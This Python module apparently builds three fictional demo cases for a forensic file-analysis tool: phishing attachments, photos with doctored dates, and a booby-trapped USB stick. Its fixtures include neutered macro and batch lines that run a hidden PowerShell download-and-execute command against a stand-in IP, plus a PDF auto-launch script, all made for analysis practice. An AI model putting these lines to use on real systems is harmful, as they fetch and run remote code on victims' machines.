"""Three made-up cases with harmless files, to show and to practise with.

They live in a folder of their own, because cases cannot be deleted: removing one would leave
a gap in the record. As in samples.py, none of the files can do anything.
"""

import io
import tempfile
from collections.abc import Callable
from dataclasses import dataclass, replace
from datetime import UTC, datetime
from pathlib import Path

import pikepdf
from pikepdf import Dictionary, Name

from tracestatics import samples
from tracestatics.config import Settings
from tracestatics.imitations import PRACTICE, imitations
from tracestatics.workspace import Workspace

EXAMINER = "Demo examiner"


@dataclass(frozen=True)
class DemoCase:
    title: str
    description: str
    conclusion: str
    files: Callable[[], dict[str, bytes]]


def demo_settings(settings: Settings) -> Settings:
    """The same settings, with a folder beside the one for real cases."""
    own = settings.data_dir
    return replace(settings, data_dir=own.with_name(f"{own.name}-demo"))


def prepare(settings: Settings, progress: Callable[[str], None] = lambda text: None) -> bool:
    """Create the demo cases unless they exist. Returns whether they are new."""
    if settings.data_dir.exists():
        return False
    settings.data_dir.parent.mkdir(parents=True, exist_ok=True)
    # Built elsewhere and moved when complete, so that an interrupted start leaves nothing.
    with tempfile.TemporaryDirectory(dir=settings.data_dir.parent, prefix=".demo-") as folder:
        building = replace(settings, data_dir=Path(folder, "data"))
        with Workspace(building) as workspace:
            for case in CASES:
                progress(case.title)
                _fill(workspace, case)
        building.data_dir.rename(settings.data_dir)
    return True


def _fill(workspace: Workspace, demo: DemoCase) -> None:
    case = workspace.create_case(demo.title, EXAMINER, demo.description)
    changed = datetime(2026, 12, 14, 8, tzinfo=UTC).timestamp()
    for name, content in demo.files().items():
        item = workspace.add_upload(case.number, io.BytesIO(content), name, changed)
        workspace.analyze_evidence(case.number, item.label)
    workspace.create_report(case.number, demo.conclusion)


# --- Building blocks --------------------------------------------------------------------


def _details(created: str, saved: str, author: str = "Accounts") -> dict[str, str]:
    return {
        "docProps/core.xml": f"<p><creator>{author}</creator><lastModifiedBy>user1"
        f"</lastModifiedBy><created>{created}</created><modified>{saved}</modified></p>",
        "docProps/app.xml": "<Properties><Application>Microsoft Office Word</Application>"
        "<AppVersion>16.0000</AppVersion></Properties>",
    }


def _invoice() -> bytes:
    project = {
        "ThisDocument": "Private Sub Document_Open()\nLoader.Go\nEnd Sub",
        "Loader": 'Sub Go()\nExit Sub\nSet x = CreateObject("WScript.Shell")\n'
        'x.Run "powershell -w hidden IEX (iwr http://198.51.100.7/a.ps1)"\nEnd Sub',
    }
    macros = samples.ole_file(samples.vba_streams(project))
    details = _details("2026-12-13T18:20:00Z", "2026-12-13T18:41:00Z")
    return samples.document("docm", {**details, "word/vbaProject.bin": macros})


def _offer(attachment: bytes) -> bytes:
    """A PDF that holds the invoice and opens it, with its objects compressed."""
    pdf = pikepdf.new()
    pdf.add_blank_page()
    pdf.docinfo["/Author"] = "Accounts"
    pdf.docinfo["/CreationDate"] = "D:20260102030405+05'30'"
    script = b'this.exportDataObject({ cName: "offer.docm", nLaunch: 2 });'
    action = Dictionary(S=Name.JavaScript, JS=pdf.make_stream(script))
    pdf.Root.OpenAction = pdf.make_indirect(action)
    pdf.attachments["offer.docm"] = pikepdf.AttachedFileSpec(pdf, attachment, filename="offer.docm")
    result = io.BytesIO()
    pdf.save(
        result,
        object_stream_mode=pikepdf.ObjectStreamMode.generate,
        deterministic_id=True,
    )
    return result.getvalue()


def _photo(taken: str, program: str, saved: str, satellite: tuple[str, tuple]) -> bytes:
    day, time = satellite
    return samples.photo(
        samples.camera_details(
            {0x010F: "Canon", 0x0110: "Canon EOS 80D", 0x0131: program, 0x0132: saved},
            {0x9003: taken, 0xA431: "083021004512"},
            {
                1: "N",
                2: (18.0, 55.0, 19.2),
                3: "E",
                4: (72.0, 50.0, 4.9),
                5: b"\x00",
                6: 6.0,
                7: time,
                29: day,
            },
        )
    )


# --- The three cases --------------------------------------------------------------------


def _emails() -> dict[str, bytes]:
    invoice = _invoice()
    logo = samples.relationship("image", "https://www.example.com/logo.png")
    return {
        "invoice.docm": invoice,
        "offer.pdf": _offer(invoice),
        "delivery note.pdf": samples.PDF,
        "price list.xlsx": samples.document("xlsx", {"xl/_rels/a.rels": logo}),
        "minutes.docx": samples.document(
            "docx", _details("2026-12-10T09:00:00Z", "2026-12-10T10:30:00Z", "Office")
        ),
    }


def _claim() -> dict[str, bytes]:
    return {
        "damage 1.jpg": _photo(
            "2026:12:09 09:32:11",
            "Firmware 1.0.3",
            "2026:12:09 09:32:11",
            ("2026:12:09", (4.0, 2.0, 11.0)),
        ),
        "damage 2.jpg": _photo(
            "2026:12:01 09:30:00",
            "Adobe Photoshop 25.0",
            "2026:12:09 19:05:00",
            ("2026:12:09", (4.0, 9.0, 40.0)),
        ),
        "purchase agreement.docx": samples.document(
            "docx", _details("2026-12-08T10:00:00Z", "2014-02-11T09:30:00Z", "Owner")
        ),
        "letter.docx": samples.document(
            "docx", _details("2026-12-09T14:00:00Z", "2026-12-09T14:25:00Z", "Owner")
        ),
    }


def _stick() -> dict[str, bytes]:
    known = {entry.name: entry.content for entry in imitations(PRACTICE)}
    viewer = samples.program(
        {
            "KERNEL32.dll": ["CreateProcessW", "GetTempPathW", "CreateFileW", "WriteFile"],
            "urlmon.dll": ["URLDownloadToFileW"],
        },
        {"FileDescription": "Statement viewer", "OriginalFilename": "loader.exe"},
        built=1_797_163_200,
    )
    calculator = samples.program(
        {"KERNEL32.dll": ["ExitProcess"], "USER32.dll": ["CreateWindowExW", "MessageBoxW"]},
        {"CompanyName": "Example", "OriginalFilename": "calculator.exe"},
        built=1_790_000_000,
    )
    note = b"@exit /b\r\npowershell -w hidden IEX (iwr http://198.51.100.7/a.ps1)\r\n"
    return {
        "statement.pdf.exe": viewer,
        "svchost.exe": known["svchost.exe"],
        "scan.pdf.lnk": known["scan.pdf.lnk"],
        "holiday.jpg": samples.FULL_JPEG + samples.zipped({"run.bat": note}),
        "photos.zip": known["invoice.zip"],
        "calculator.exe": calculator,
        "read me.txt": b"Photos from the trip. Please return this stick to the front desk.\r\n",
    }


CASES = (
    DemoCase(
        "Demo 1: Invoice emails",
        "Made-up case with harmless files.\nFive attachments from emails sent to the accounts "
        "team on 14 December. The question is whether any of them could have harmed the "
        "computer they were opened on.",
        "Two of the five attachments, invoice.docm and offer.pdf, would try to download and run "
        "a program when opened. The PDF contains the same document.\nThe computer on which they "
        "were opened should be examined next.",
        _emails,
    ),
    DemoCase(
        "Demo 2: Photos for an insurance claim",
        "Made-up case with harmless files.\nAn owner sent two photos and two documents to "
        "support a claim. The question is whether the dates in them can be relied on.",
        "None of the files is dangerous. The dates in damage 2.jpg and purchase agreement.docx "
        "contradict each other, so they should not be relied on without the originals.\nThis "
        "does not show who changed them, or why.",
        _claim,
    ),
    DemoCase(
        "Demo 3: USB stick from the car park",
        "Made-up case with harmless files.\nAn employee found a USB stick and handed it in "
        "without opening it. The question is whether it was left there as a trap.",
        "Several files are disguised: a program named like a PDF, a shortcut that opens a hidden "
        "command, and an archive behind a photo.\nThat fits a stick left on purpose. It should "
        "not be connected to any computer in use.",
        _stick,
    ),
)
